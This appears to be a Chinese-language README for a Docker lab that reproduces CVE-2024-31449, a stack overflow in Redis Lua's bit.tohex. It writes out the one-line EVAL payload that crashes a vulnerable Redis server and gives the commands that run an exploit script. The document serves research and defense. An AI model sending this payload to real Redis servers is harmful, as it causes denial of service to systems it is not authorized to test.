# CVE-2024-31449 — Redis Lua `bit.tohex` 栈缓冲区溢出

> 仅供授权安全研究与防御学习。认证后 **DoS**（理论上存在 RCE 可能但极难）。

复现 Redis CVE-2024-31449：Lua `bit.tohex` 函数在第二参数为 `INT32_MIN`（-2147483648）时，取反溢出导致循环次数爆炸，引发栈缓冲区溢出，单条 `EVAL` 命令即可令 Redis 进程 SIGSEGV 崩溃。

## 快速开始

```bash
# 1. 启动漏洞环境 (Redis 7.2.4)
bash scripts/start.sh

# 2. 验证环境
bash scripts/verify.sh

# 3. 触发漏洞 → Redis 崩溃 (DoS)
python3 src/exploit.py --rhost 127.0.0.1 --rport 6379

# 4. 仅探测不崩溃
python3 src/exploit.py --rhost 127.0.0.1 --rport 6379 --no-crash

# 5. 停止环境
bash scripts/stop.sh
```

## 目录结构

```
.
├── Dockerfile              # redis:7.2.4-bookworm 漏洞镜像
├── docker-compose.yml      # 复现环境编排
├── src/exploit.py          # 利用脚本 (RESP 客户端 + 溢出触发)
├── scripts/
│   ├── start.sh            # 启动环境
│   ├── verify.sh           # 验证 bit 库
│   └── stop.sh             # 停止环境
└── docs/
    └── vuln-analysis.md    # 漏洞深度分析 (信息/成因/危害/利用/修复)
```

## 核心要点

- **漏洞点**：`deps/lua/src/lua_bit.c` 的 `bit_tohex()`，`INT32_MIN` 取反溢出
- **触发**：`EVAL "return bit.tohex(65535, -2147483648)" 0`
- **效果**：Redis 进程 SIGSEGV 崩溃（DoS），容器退出码 139
- **认证要求**：需可执行 `EVAL`（`+@scripting` 或 `+@all`）
- **RCE**：理论可能，但受限于 hex 字符集 + Stack Canary/ASLR/NX/PIE/RELRO，实战极难

## 相关链接

- 漏洞分析文档：[docs/vuln-analysis.md](docs/vuln-analysis.md)
- NVD：https://nvd.nist.gov/vuln/detail/CVE-2024-31449
- 修复 commit：https://github.com/redis/redis/commit/3a2669e8aea6723a7a3fb9daf0ea888435df9191

## 免责声明

仅用于授权安全研究、CTF 与防御学习。请勿用于未授权目标。
